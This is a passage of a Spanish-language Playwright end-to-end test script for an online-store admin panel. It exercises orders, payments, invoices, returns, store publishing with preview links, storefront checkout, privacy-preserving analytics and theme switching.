    await pag.fill(".hoja #postalCode", "13240"); await pag.click(".hoja button[type=submit]"); await aviso("Dirección añadida")
    comprobar(await sale("Direcciones (1)", "13240 La Solana", "Envío habitual", "Facturación habitual"), "La primera dirección queda como habitual para envíos y facturas", ancho)
    await pag.goto(f"{BASE}/clientes/grupos?tienda={tienda}", wait_until="networkidle")
    await medir(pag, ancho, "grupos-vacio")
    await pag.click("text=Crear grupo"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    await pag.fill(".hoja #name", "Clientes del club"); await pag.click(".hoja button[type=submit]"); await aviso("Grupo creado")
    await pag.goto(ficha_cliente, wait_until="networkidle")
    await pag.check("input[name=segmentIds]"); await pag.click("text=Guardar los grupos"); await aviso("Grupos guardados")
    await medir(pag, ancho, "cliente-completo")
    await pag.goto(f"{BASE}/clientes/grupos?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Clientes del club", "1 cliente"), "El grupo cuenta a su cliente", ancho)
    await medir(pag, ancho, "grupos")
    await pag.click("text=Ver clientes"); await pag.wait_for_url("**grupo=**")
    en_lista = " ".join((await pag.inner_text("#lista-clientes")).split())
    comprobar("Lucía Ortega Ruiz de la Hermosa y Villanueva" in en_lista, "Desde el grupo se llega a la lista de sus clientes", ancho)
    await medir(pag, ancho, "clientes")
    await pag.fill("#busca-clientes", "nadie con este nombre"); await pag.click("form[role=search] button"); await pag.wait_for_selector("text=Ningún cliente coincide")
    await medir(pag, ancho, "clientes-sin-coincidencias")
    # ───── Pedidos: apuntar uno a mano, cobrarlo por transferencia, cancelar otro y buscarlos ─────
    await pag.goto(f"{BASE}/productos/{tienda}/{producto}", wait_until="networkidle")
    await pag.click("text=Añadir variante"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #title", "XL · Rojo"); await pag.fill(".hoja #sku", f"MAI-{ancho}-XL"); await pag.fill(".hoja #amount", "66")
    for etiqueta, valor in (("Talla", "XL"), ("Color", "Rojo")):
        await pag.locator(".hoja .campo", has_text=etiqueta).locator("select").select_option(label=valor)
    await pag.click(".hoja button[type=submit]"); await aviso("Variante añadida")
    cliente_largo = "Lucía Ortega Ruiz de la Hermosa y Villanueva"
    await pag.goto(f"{BASE}/pedidos?tienda={tienda}", wait_until="networkidle")
    comprobar("No hay pedidos en marcha" in await pag.inner_text("main"), "Una tienda sin pedidos lo dice y ofrece apuntar uno", ancho)
    await medir(pag, ancho, "pedidos-vacio")

    async def elegir_producto():
        valor = await pag.eval_on_selector("#producto", "(s, n) => [...s.options].find(o => o.text.startsWith(n)).value", nombre_producto)
        await pag.select_option("#producto", valor); await pag.wait_for_selector("#precio")

    await pag.locator("a", has_text="Crear pedido").first.click(); await pag.wait_for_url("**/pedidos/nuevo**"); await pag.wait_for_load_state("networkidle")
    await medir(pag, ancho, "pedido-nuevo")
    await pag.click("main form button[type=submit]")
    comprobar(await sale("Elige un cliente o escribe el correo de quien compra", "Añade al pedido al menos un producto"), "Un pedido sin cliente ni productos no se guarda, y se dice qué falta", ancho)
    await medir(pag, ancho, "pedido-nuevo-error")
    await pag.select_option("#customerId", label=f"{cliente_largo} · {correo_cliente}")
    await pag.wait_for_function("document.querySelector('#direccion')?.options.length === 2")
    comprobar(await pag.input_value("#direccion") != "" and "13240 La Solana" in await pag.inner_text("#direccion"), "Al elegir al cliente se propone su dirección habitual de envío", ancho)
    await pag.fill("#customerNote", "Llamar antes de entregar.")
    comprobar(await pag.locator("#envio option").count() == 2, "Para una dirección de España solo se ofrecen los envíos que llegan a España", ancho)
    await pag.select_option("#envio", await pag.eval_on_selector("#envio", "s => [...s.options].find(o => o.text.startsWith('Envío estándar')).value"))
    await pag.click("#busca-producto"); await pag.keyboard.type("nada-de-esto", delay=15); await pag.keyboard.press("Enter")
    comprobar(await sale("Nada coincide", "No hay ningún producto con «nada-de-esto»"), "Buscar un producto que no existe lo dice, sin enviar el formulario", ancho)
    await medir(pag, ancho, "pedido-nuevo-sin-resultados")
    await pag.fill("#busca-producto", "Sierra Nevada"); await pag.click("main .barra-f button"); await pag.wait_for_selector("#producto")
    await elegir_producto(); await pag.wait_for_selector("#variante")
    comprobar(await pag.input_value("#precio") == "64,50" and await pag.input_value("#unidades") == "1", "Al elegir el producto sale el precio del catálogo de su variante principal", ancho)
    await pag.select_option("#variante", label=f"XL · Rojo (MAI-{ancho}-XL)")
    comprobar(await pag.input_value("#precio") == "66,00", "Al cambiar de variante cambia el precio propuesto", ancho)
    await medir(pag, ancho, "pedido-nuevo-linea")
    await pag.click("main form button[type=submit]")
    comprobar(await sale("Has empezado una línea"), "Con una línea a medio poner no se guarda: se avisa en vez de perderla", ancho)
    await pag.click("main button:has-text('Añadir al pedido')")
    comprobar(await sale("Qué lleva (1)", "XL · Rojo · 66,00 €", "Envío: Envío estándar", "Gratis") and "Has empezado" not in await pag.inner_text("main"), "La línea pasa a la lista con su importe, y con 66 € el envío sale gratis", ancho)
    await elegir_producto()
    comprobar(await pag.locator("#variante option").count() == 1, "Una variante ya puesta no se puede poner dos veces", ancho)
    await pag.fill("#unidades", ""); await pag.fill("#precio", ""); await pag.click("main button:has-text('Añadir al pedido')"); await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "pedido-nuevo-linea-error")
    await pag.click("#unidades"); await pag.keyboard.type("1", delay=60); await pag.click("#precio"); await pag.keyboard.type("50", delay=60)
    comprobar(await pag.input_value("#unidades") == "1" and await pag.input_value("#precio") == "50", "En la línea, al corregir escribiendo, cada cosa queda en su campo", ancho)
    await pag.keyboard.press("Enter")
    comprobar(await sale("Qué lleva (2)", "L · Rojo · 50,00 €", "1 × 50,00 €", "Gratis", "Total, impuestos incluidos", "116,00 €"), "Intro añade la segunda línea y el total suma las dos", ancho)
    await medir(pag, ancho, "pedido-nuevo-con-lineas")
    await pag.click("main form button[type=submit]")
    comprobar(await sale("XL · Rojo» no queda ninguna disponible"), "Si de algo no quedan existencias, el pedido no se guarda y se dice de qué", ancho)
    await medir(pag, ancho, "pedido-nuevo-sin-existencias")
    await pag.locator("main .fila", has_text="XL · Rojo").locator("text=Quitar").click()
    comprobar(await sale("Envío: Envío estándar", "4,95 €", "54,95 €") and "Gratis" not in await pag.inner_text("main .lista.plana") and "no queda ninguna" not in await pag.inner_text("main"), "Al quitar la línea sin existencias se va su aviso; al bajar de 60 €, el envío deja de ser gratis y el total lo suma", ancho)
    await medir(pag, ancho, "pedido-nuevo-con-envio")
    await pag.click("main form button[type=submit]"); await aviso("creado")
    await pag.wait_for_url(re.compile(r"/pedidos/[0-9a-f-]{36}/[0-9a-f-]{36}$")); await pag.wait_for_load_state("networkidle")
    ficha_pedido = pag.url
    comprobar(await sale("Pedido #1001", "Pendiente", "Sin cobrar", "L · Rojo · 50,00 €", "1 × 50,00 € · impuesto del 21 %", "Apartadas en Almacén principal", "Envío: Envío estándar", "4,95 €", "13240 La Solana", "Llamar antes de entregar.", "Pedido creado", "Cobrar 54,95 €", "Todavía no se ha cobrado"),
              "El pedido abre su ficha con la línea, el género apartado, el envío, la dirección, la nota y el historial", ancho)
    await medir(pag, ancho, "pedido-pendiente")
    await pag.click("text=Cobrar 54,95"); await pag.wait_for_selector(".hoja")
    await pag.select_option(".hoja #paymentMethodId", label="Transferencia bancaria")
    await medir(pag, ancho, "hoja-cobrar", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Cobro apuntado")
    comprobar(await sale("A la espera", "Confirmar que ha llegado el dinero", "Sin cobrar") and await pag.locator("text=Cobrar 54,95").count() == 0, "Con una transferencia, el pedido queda a la espera y no ofrece cobrar otra vez", ancho)
    await medir(pag, ancho, "pedido-a-la-espera")
    await pag.click("text=Confirmar que ha llegado el dinero"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-confirmar-cobro", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Pedido cobrado")
    comprobar(await sale("Confirmado", "Cobrado el", "Pedido confirmado", "Este pedido está cobrado", "Todavía no ha salido", "Dar salida al pedido", "Devolver el dinero") and await pag.locator("main button").count() == 2, "Confirmado el dinero, el pedido queda cobrado y ofrece darle salida o devolver el dinero", ancho)
    await medir(pag, ancho, "pedido-cobrado")
    # ───── Facturas: la primera vez faltan los datos fiscales; después la factura sale sola al cobrar ─────
    if ancho == ANCHOS[0][0]:
        comprobar(await sale("no se ha emitido su factura", "Poner los datos fiscales"), "Sin datos fiscales, el pedido cobrado dice que no tiene factura y qué falta", ancho)
        await pag.click("text=Poner los datos fiscales"); await pag.wait_for_url("**/configuracion/organizacion"); await pag.wait_for_load_state("networkidle")
        comprobar(await sale("Datos para las facturas", "Sin estos datos, los pedidos se cobran pero no se emite su factura"), "La organización explica para qué hacen falta los datos fiscales", ancho)
        # Ya con la pantalla nueva pintada (la dirección cambia un instante antes): el aviso del pedido no la acompaña.
        comprobar(await pag.locator(".breve.ver").count() == 0, "Al cambiar de pantalla no se queda el aviso de la anterior («Pedido cobrado»)", ancho)
        await medir(pag, ancho, "organizacion-sin-datos-fiscales")
        await pag.fill("#org-legalName", "Mis Tiendas Online, Sociedad Limitada"); await pag.fill("#org-taxId", "B12345675")
        await pag.fill("#org-line1", "Calle Real, 1"); await pag.fill("#org-postalCode", "13240"); await pag.fill("#org-city", "La Solana"); await pag.fill("#org-region", "Ciudad Real")
        await pag.click("text=Guardar los datos fiscales"); await pag.wait_for_selector("#org-taxId[aria-invalid=true]")
        comprobar("NIF no es válido" in await pag.inner_text("main"), "Un NIF mal escrito se rechaza en su campo", ancho)
        await medir(pag, ancho, "organizacion-nif-malo")
        await pag.fill("#org-taxId", ""); await pag.click("#org-taxId"); await pag.keyboard.type("B12345674", delay=30)
        comprobar(await pag.locator("main .campo .err").count() == 0 and await pag.input_value("#org-city") == "La Solana", "Al corregir el NIF se quita su error y lo demás sigue escrito", ancho)
        await pag.click("text=Guardar los datos fiscales"); await aviso("Datos fiscales guardados")
        await medir(pag, ancho, "organizacion-con-datos-fiscales")
        await pag.goto(ficha_pedido, wait_until="networkidle")
        comprobar(await sale("Está cobrado y todavía no tiene factura", "Emitir la factura"), "Con los datos fiscales puestos, el pedido ofrece emitir la factura que le faltaba", ancho)
        await pag.click("text=Emitir la factura"); await aviso("Factura emitida")
    comprobar(await sale("Factura", "Factura ·", "54,95 €") and await pag.locator("main a:has-text('Ver')").count() >= 1, "El pedido cobrado tiene su factura, por el total con el envío", ancho)
    numero_factura = re.search(r"[A-Z0-9]+-\d{4}-\d{4}", await pag.inner_text("main")).group(0)
    await pag.locator("main a[aria-label^='Ver la factura']").first.click(); await pag.wait_for_url("**/pedidos/facturas/**"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale(numero_factura, "Mis Tiendas Online, Sociedad Limitada", "NIF B12345674", cliente_largo, "13240 La Solana", "Gastos de envío: Envío estándar", "Base imponible", "Cuota", "54,95 €", "Imprimir o guardar en PDF"),
              "El documento de la factura trae vendedor, cliente, líneas con el envío, desglose y total", ancho)
    await medir(pag, ancho, "factura")
    await pag.emulate_media(media="print")
    comprobar(await pag.locator(".lateral, .inferior, .no-imprimir").evaluate_all("els => els.every(e => getComputedStyle(e).display === 'none')"), "Al imprimir solo sale la factura, sin menús ni botones", ancho)
    await pag.screenshot(path=str(SALIDA / f"{ancho}-factura-impresa.png"), full_page=True)
    if ancho == ANCHOS[-1][0]:
        await pag.pdf(path=str(SALIDA / "factura.pdf"), format="A4", print_background=True)
    await pag.emulate_media(media="screen")
    await pag.goto(ficha_pedido, wait_until="networkidle")
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("1 unidad apartada para pedidos"), "Las existencias cuentan lo apartado para el pedido", ancho)
    await pag.goto(ficha_pedido, wait_until="networkidle")
    await pag.click("text=Dar salida al pedido"); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja #carrier"); await pag.keyboard.type("Correos", delay=20); await pag.click(".hoja #trackingNumber"); await pag.keyboard.type("PK123456789ES", delay=15)
    await pag.fill(".hoja #trackingUrl", "seguimiento del paquete"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("https://" in await pag.inner_text(".hoja .campo .err") and await pag.input_value(".hoja #carrier") == "Correos", "Una dirección de seguimiento mal escrita se rechaza en su campo sin perder lo demás", ancho)
    await medir(pag, ancho, "hoja-dar-salida-error", completa=False)
    await pag.fill(".hoja #trackingUrl", "https://www.correos.es/es/es/herramientas/localizador/envios/detalle?tracking-number=PK123456789ES")
    await pag.click(".hoja button[type=submit]"); await aviso("su género ha salido del almacén")
    comprobar(await sale("Completado", "Salió el", "Correos · seguimiento PK123456789ES · desde Almacén principal", "Ha salido del almacén", "Pedido completado", "Este pedido ya ha salido", "Devoluciones (0)") and await pag.locator("main button").count() == 2
              and await pag.locator("main button:has-text('Actualizar')").count() == 1 and "Apartadas" not in await pag.inner_text("main") and await pag.locator("main a:has-text('Seguir')").count() == 1,
              "Con la salida, el pedido queda completado, con su seguimiento, y solo ofrece actualizar el envío o apuntar una devolución", ancho)
    await medir(pag, ancho, "pedido-completado")
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Venta", "«Pedido #1001»") and "apartadas para pedidos" not in await pag.inner_text("main"), "Las unidades han salido del almacén como venta y ya no están apartadas", ancho)
    await medir(pag, ancho, "existencias-tras-la-venta")
    await pag.goto(ficha_pedido, wait_until="networkidle")
    await pag.click("text=Apuntar una devolución"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("Apunta al menos una unidad" in await pag.inner_text(".hoja"), "Una devolución sin unidades no se guarda, y se dice", ancho)
    await medir(pag, ancho, "hoja-devolucion-error", completa=False)
    vuelve = ".hoja input[id^='vuelve-']"
    await pag.fill(vuelve, "2"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("solo queda 1 por devolver" in await pag.inner_text(".hoja"), "No se puede devolver más de lo que se llevó", ancho)
    await pag.fill(vuelve, ""); await pag.click(vuelve); await pag.keyboard.type("1", delay=60); await pag.click(".hoja #reason"); await pag.keyboard.type("Talla equivocada", delay=15)
    comprobar(await pag.input_value(vuelve) == "1" and await pag.input_value(".hoja #reason") == "Talla equivocada", "En la hoja de devolución, cada cosa queda en su campo", ancho)
    await medir(pag, ancho, "hoja-devolucion", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Devolución apuntada")
    comprobar(await sale("Género devuelto", "Dinero devuelto en parte", "Devoluciones (1)", "«Talla equivocada»", "dinero devuelto: 50,00 €", "Devolución de género") and await pag.locator("main button").count() == 0,
              "La devolución queda apuntada con su dinero (sin los gastos de envío) y, devuelto todo, no hay más que apuntar", ancho)
    await medir(pag, ancho, "pedido-con-devolucion")
    comprobar(await sale("Facturas (2)", "Factura rectificativa", "-50,00 €"), "Devolver el dinero de lo devuelto emite una rectificativa por ese importe, sin el envío", ancho)
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Devolución", "«Devolución del pedido #1001»", "+1"), "La unidad devuelta ha vuelto a entrar en el almacén", ancho)

    await pag.goto(f"{BASE}/pedidos/nuevo?tienda={tienda}", wait_until="networkidle")
    await pag.click("#email"); await pag.keyboard.type("no-es-un-correo", delay=15)
    await elegir_producto(); await pag.fill("#unidades", "2"); await pag.click("main button:has-text('Añadir al pedido')"); await pag.wait_for_selector("#total-pedido")
    await pag.click("main form button[type=submit]"); await pag.wait_for_selector("main .campo .err")
    comprobar("correo" in (await pag.inner_text("main .campo .err")).lower(), "Un correo mal escrito se rechaza en su campo", ancho)
    await medir(pag, ancho, "pedido-nuevo-correo-malo")
    await pag.fill("#email", f"mostrador.{ancho}@ejemplo.es"); await pag.click("main form button[type=submit]"); await aviso("creado")
    await pag.wait_for_url(re.compile(r"/pedidos/[0-9a-f-]{36}/[0-9a-f-]{36}$")); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("Pedido #1002", "Sin dirección de envío", "L · Rojo · 129,00 €"), "Un pedido sin ficha de cliente se guarda con su correo y sin dirección", ancho)
    await pag.click("text=Cobrar 129,00"); await pag.wait_for_selector(".hoja"); await pag.select_option(".hoja #paymentMethodId", label="Pago de prueba")
    await pag.click(".hoja button[type=submit]"); await aviso("Cobro apuntado")
    comprobar(await sale("Confirmado", "Cobrado", "Para cancelarlo, devuelve antes el dinero", "Devolver el dinero"), "El pago de prueba cobra al momento; cobrado, para cancelar hay que devolver antes el dinero", ancho)
    await pag.click("text=Devolver el dinero"); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja #reason"); await pag.keyboard.type("Lo ha pedido el cliente", delay=15)
    await medir(pag, ancho, "hoja-devolver-dinero", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Devolución apuntada")
    comprobar(await sale("Dinero devuelto", "«Lo ha pedido el cliente»", "Se ha devuelto el dinero: este pedido ya no sale", "Has devuelto el dinero. Cancela el pedido") and await pag.locator("main button").count() == 1 and "dale salida" not in await pag.inner_text("main"),
              "Devuelto el dinero, el pedido ya no sale y solo ofrece cancelarlo", ancho)
    await medir(pag, ancho, "pedido-con-dinero-devuelto")
    comprobar(await sale("Facturas (2)", "Factura rectificativa", "-129,00 €"), "El pago de prueba emite la factura al momento, y devolver el dinero la rectifica entera", ancho)
    await pag.click("text=Cancelar el pedido"); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja #reason"); await pag.keyboard.type("El cliente se ha arrepentido", delay=15)
    await medir(pag, ancho, "hoja-cancelar-pedido", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Pedido cancelado")
    comprobar(await sale("Cancelado el", "«El cliente se ha arrepentido»", "Dinero devuelto", "Pedido cancelado") and await pag.locator("main button").count() == 0 and "Apartadas" not in await pag.inner_text("main"),
              "Cancelado, el pedido suelta su género y ya no ofrece nada", ancho)
    await medir(pag, ancho, "pedido-cancelado")
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("Venta") and "apartadas para pedidos" not in await pag.inner_text("main"), "Al cancelar, lo apartado para ese pedido vuelve a estar disponible", ancho)

    # ───── Publicar la tienda: con todo lo que pide se abre al público; retirada, deja de verse ─────
    await pag.goto(f"{BASE}/tiendas/{tienda}", wait_until="networkidle")
    publicacion = pag.locator("section.tarjeta:has(h2:text-is('Publicación'))")
    comprobar(await publicacion.locator(".marca-req.bien").count() == 5 and await publicacion.locator(".marca-req.aviso").count() == 0 and await publicacion.locator("button:has-text('Publicar la tienda')").is_enabled(),
              "Con producto, cobro, envío, datos fiscales y correo, la lista para publicar sale entera hecha y deja publicar", ancho)
    await medir(pag, ancho, "tienda-lista-para-publicar")
    fuera = await nav.new_context(bypass_csp=True, locale="es-ES")
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}/products")
    comprobar(r.status == 404, "Antes de publicarla, quien no ha entrado no ve nada de la tienda", ancho)
    # Vista previa: un enlace privado deja ver la tienda sin publicar; anulado, deja de valer.
    await publicacion.locator("text=Sacar un enlace de vista previa").click(); await pag.wait_for_selector("#enlace-vista")
    url_vista = await pag.input_value("#enlace-vista")
    clave_vista = url_vista.split("/vista/")[-1]
    comprobar(re.search(rf"/{tienda}/vista/[0-9a-f]{{32}}\.", url_vista) is not None and await sale("Vale hasta el"), "La vista previa da un enlace privado de la tienda y dice hasta cuándo vale", ancho)
    await medir(pag, ancho, "tienda-vista-previa")
    r = await fuera.request.get(f"http://localhost:4102/api/v1/storefront/{tienda}", headers={"x-zoco-vista": clave_vista})
    comprobar(r.status == 200 and (await r.json())["preview"] is True, "Con la clave del enlace se ve la tienda sin publicar", ancho)
    await publicacion.locator("text=Anular los enlaces dados").click(); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-anular-vista-previa", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Enlaces de vista previa anulados")
    r = await fuera.request.get(f"http://localhost:4102/api/v1/storefront/{tienda}", headers={"x-zoco-vista": clave_vista})
    comprobar(r.status == 404 and await pag.locator("#enlace-vista").count() == 0, "Anulados, los enlaces dados dejan de valer", ancho)
    await publicacion.locator("button:has-text('Publicar la tienda')").click(); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("¿Publicar la tienda?", "cualquiera podrá ver los productos"), "Antes de publicar se explica qué pasa y que se puede retirar", ancho)
    await medir(pag, ancho, "hoja-publicar-tienda", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Tienda publicada")
    comprobar(await sale("Abierta al público desde el", "Retirar de internet", "Ver la tienda") and "Publicada" in await pag.inner_text(".cabecera") and await pag.locator("text=Sacar un enlace de vista previa").count() == 0,
              "Publicada: la cabecera y la tarjeta lo dicen, enlaza a la tienda, ofrece retirarla y ya no hace falta la vista previa", ancho)
    await medir(pag, ancho, "tienda-publicada")
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}/products")
    datos = await r.json() if r.ok else {}
    comprobar(r.status == 200 and datos.get("total", 0) >= 1 and all("costAmount" not in json.dumps(p) for p in datos.get("data", [])),
              "Publicada, quien no ha entrado ve sus productos con precio y sin nada interno", ancho)
    # Una compra desde fuera, por la API pública: llega al panel como pedido de la tienda online.
    E = f"{BASE}/api/v1/storefront/{tienda}"
    publica = await (await fuera.request.get(E)).json()
    carrito = (await (await fuera.request.post(E + "/carts")).json())["token"]
    ficha = await (await fuera.request.get(f"{E}/products/{datos['data'][0]['slug']}")).json()
    variante = next(v for v in ficha["variants"] if v["available"])
    r = await fuera.request.post(f"{E}/carts/{carrito}/items", data={"variantId": variante["id"], "quantity": 1})
    envio = (await (await fuera.request.get(f"{E}/carts/{carrito}/shipping-options?country=ES")).json())["data"][0]
    transferencia = next(f for f in publica["paymentMethods"] if f["provider"] == "transferencia")
    r = await fuera.request.post(f"{E}/carts/{carrito}/checkout", data={"email": f"compradora-{ancho}@ejemplo.es", "paymentMethodId": transferencia["id"], "shippingMethodId": envio["id"],
        "shippingAddress": {"name": "Marta Sánchez Prieto", "line1": "Calle del Rosario, 8", "city": "La Solana", "postalCode": "13240", "country": "ES"}})
    compra = await r.json()
    comprobar(r.status == 201 and compra["order"]["payment"]["status"] == "pending", "Desde fuera se llena un carrito y se paga por transferencia", ancho)
    await pag.goto(f"{BASE}/pedidos?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale(compra["order"]["name"] + " · Marta Sánchez Prieto"), "El pedido de la tienda online sale en la lista de pedidos", ancho)
    de_la_web = (await api(pag, "GET", f"/stores/{tienda}/orders?q=compradora-{ancho}"))["datos"]["data"][0]["id"]
    await pag.goto(f"{BASE}/pedidos/{tienda}/{de_la_web}", wait_until="networkidle")
    comprobar(await sale("Marta Sánchez Prieto", "Desde", "La tienda online", "Hecho el", "Pedido hecho en la tienda online", "Confirmar que ha llegado el dinero"), "El pedido de la tienda online llega al panel diciendo de dónde viene, con su cliente y su cobro a la espera", ancho)
    await medir(pag, ancho, "pedido-de-la-tienda-online")
    # Análisis. Antes de que entre nadie: las ventas salen de los pedidos y de las visitas dice que aún no hay, sin pintar ceros.
    await pag.goto(BASE + "/analisis?tienda=" + tienda, wait_until="networkidle")
    antes_de_entrar = await pag.inner_text("main")
    sin_contar = "Todavía no ha entrado nadie que contar" in antes_de_entrar
    if sin_contar:
        comprobar(await sale("comparado con los 30 días anteriores", "Pedidos cobrados", "Ventas por día", "Sin visitas en estos días", "De entrar a comprar"), "Análisis, sin visitas: enseña lo vendido y dice que aún no ha entrado nadie", ancho)
        await medir(pag, ancho, "analisis-sin-visitas")
    # Alguien entra desde un buscador con un navegador normal, mira un producto y se va: el panel lo cuenta sin saber quién es.
    visita = await nav.new_context(viewport={"width": 390, "height": 844}, user_agent=NAVEGADOR_NORMAL, locale="es-ES")
    pv = await visita.new_page()
    await pv.goto(f"{TIENDA_PUBLICA}/{tienda}", wait_until="networkidle", referer="https://www.google.com/search?q=tienda"); await pv.wait_for_timeout(500)
    comprobar(not await visita.cookies() and await pv.evaluate("() => localStorage.length + sessionStorage.length") == 0, "Entrar en la tienda no deja cookies ni guarda nada en el navegador de quien entra", ancho)
    await pv.goto(f"{TIENDA_PUBLICA}/{tienda}/producto/{datos['data'][0]['slug']}", wait_until="networkidle"); await pv.wait_for_timeout(500)
    await visita.close()
    cifras = (await api(pag, "GET", f"/analytics?storeId={tienda}"))["datos"]
    comprobar(cifras["counting"] is True and cifras["totals"]["visitors"] >= 1 and cifras["funnel"]["sawProduct"] >= 1 and any(o["source"] == "google.com" for o in cifras["sources"]) and any(a["device"] == "movil" for a in cifras["devices"]),
              "La visita queda contada: un visitante, que vio un producto, que vino de google.com, con el móvil", ancho)
    comprobar(not any(k in json.dumps(cifras) for k in ("iPhone", "Mozilla", "127.0.0.1", "::1")), "En las cifras no hay ni rastro del navegador ni de la dirección de quien entró", ancho)
    await pag.goto(BASE + "/analisis?tienda=" + tienda, wait_until="networkidle")
    comprobar(await sale("Visitantes por día", "Vieron un producto", "google.com", "Móvil", "Productos") and "Todavía no ha entrado nadie que contar" not in await pag.inner_text("main"),
              "Análisis, con visitas: visitantes, el camino hasta la compra, de dónde vienen y con qué aparato", ancho)
    await medir(pag, ancho, "analisis-con-visitas")
    for periodo, texto in (("7", "comparado con los 7 días anteriores"), ("mes", "Del 1 ")):
        await pag.click(f".pestanas a[href*='periodo={periodo}']"); await pag.wait_for_url(f"**/analisis?periodo={periodo}*")
        comprobar(await sale(texto) and await pag.get_attribute(".pestanas a[aria-current=page]", "href") == f"/analisis?periodo={periodo}&tienda={tienda}", f"Análisis: el periodo «{periodo}» se elige con un toque y conserva la tienda", ancho)
    await medir(pag, ancho, "analisis-este-mes")
    await pag.goto(BASE + "/analisis", wait_until="networkidle")
    comprobar(await sale("Pedidos cobrados", "comparado con los 30 días anteriores"), "Análisis de todas las tiendas juntas", ancho)
    await medir(pag, ancho, "analisis-todas")
    # El asistente de IA. En este recorrido la IA no está conectada (no hay clave): el botón está en todas las pantallas y, al
    # abrirlo, dice qué falta y dónde se conecta, sin llamar a nadie. Con la IA en marcha se recorre en scripts/recorrido-asistente.sh.
    boton = ".asis-btn" if ancho < 1000 else ".asis-lat"
    comprobar(await pag.locator(boton).is_visible() and await pag.locator(".asis").count() == 0, "El botón del asistente de IA está a la vista y el asistente, recogido", ancho)
    await pag.click(boton); await pag.wait_for_selector(".asis.ver"); await pag.wait_for_selector(".asis-hilo >> text=La IA todavía no está conectada")
    comprobar("Estás en: Análisis" in await pag.inner_text(".asis-cab") and await pag.locator("#asis-txt").is_disabled() and await pag.locator(".asis-ideas").count() == 0,
              "Asistente sin IA conectada: dice dónde estás y qué falta, y no deja escribir ni ofrece preguntas", ancho)
    await medir(pag, ancho, "asistente-sin-conectar", completa=False)
    await pag.click(".asis-hilo >> text=Ver cómo se conecta"); await pag.wait_for_url("**/configuracion/ia")
    if await pag.locator(".asis.ver").count(): await pag.click(".asis-cerrar")
    comprobar(await sale("La IA no está conectada", "console.anthropic.com", "ZOCO_IA_CLAVE", "Pendiente de aprobar", "Director", "Hasta dónde llega") and "Gasto y parada" not in await pag.inner_text("main"),
              "Configuración › IA sin clave: explica cómo conectarla y enseña el agente; sin IA no hay gasto ni nada que parar", ancho)
    await medir(pag, ancho, "config-ia-sin-conectar")
    await pag.goto(f"{BASE}/pedidos/{tienda}/{de_la_web}", wait_until="networkidle")  # de vuelta al pedido, que el recorrido sigue con él
    # La compradora se arrepiente y llama: se cancela en el panel y su enlace lo dice.
    await pag.click("text=Cancelar el pedido"); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja #reason"); await pag.keyboard.type("Lo ha pedido la clienta por teléfono", delay=10)
    await pag.click(".hoja .btn.principal"); await aviso("Pedido cancelado")
    visto = await (await fuera.request.get(f"{E}/orders/{compra['orderToken']}")).json()
    comprobar(visto["status"] == "cancelled" and visto["name"] == compra["order"]["name"], "Con su enlace, quien compró ve que su pedido está cancelado", ancho)
    await pag.goto(f"{BASE}/tiendas/{tienda}", wait_until="networkidle")
    # El aspecto: las ocho plantillas, cambiar a otra (el público la ve al momento) y volver.
    await pag.goto(f"{BASE}/tiendas/{tienda}/aspecto", wait_until="networkidle")
    comprobar(await pag.locator(".eleccion").count() == 8 and await sale("Ahora se ve con «Lujo sereno»", "Moda editorial", "Alegre y de barrio", "En uso"), "El aspecto enseña las ocho plantillas y cuál está en uso", ancho)
    await medir(pag, ancho, "tienda-aspecto")
    await pag.locator(".eleccion", has_text="Moda editorial").locator("button").click(); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("¿Usar «Moda editorial»?", "El público verá la tienda con esta plantilla"), "Antes de cambiar de plantilla se explica qué pasa", ancho)
    await medir(pag, ancho, "hoja-usar-plantilla", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("La tienda ya se ve con «Moda editorial»")
    comprobar(await sale("Ahora se ve con «Moda editorial»") and await pag.locator(".eleccion.elegida", has_text="Moda editorial").count() == 1, "Elegida, la plantilla queda en uso", ancho)
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")
    comprobar((await r.json())["theme"]["template"] == "moda-editorial", "El público ve la tienda con la plantilla elegida", ancho)
    await pag.locator(".eleccion", has_text="Lujo sereno").locator("button").click(); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja .btn.principal"); await aviso("La tienda ya se ve con «Lujo sereno»")
    temas = (await api(pag, "GET", f"/stores/{tienda}/themes"))["datos"]
    comprobar(len(temas["data"]) == 2 and temas["activeTemplate"] == "lujo-sereno", "Volver a la de antes deja los dos temas guardados y vuelve a estar en uso la primera", ancho)
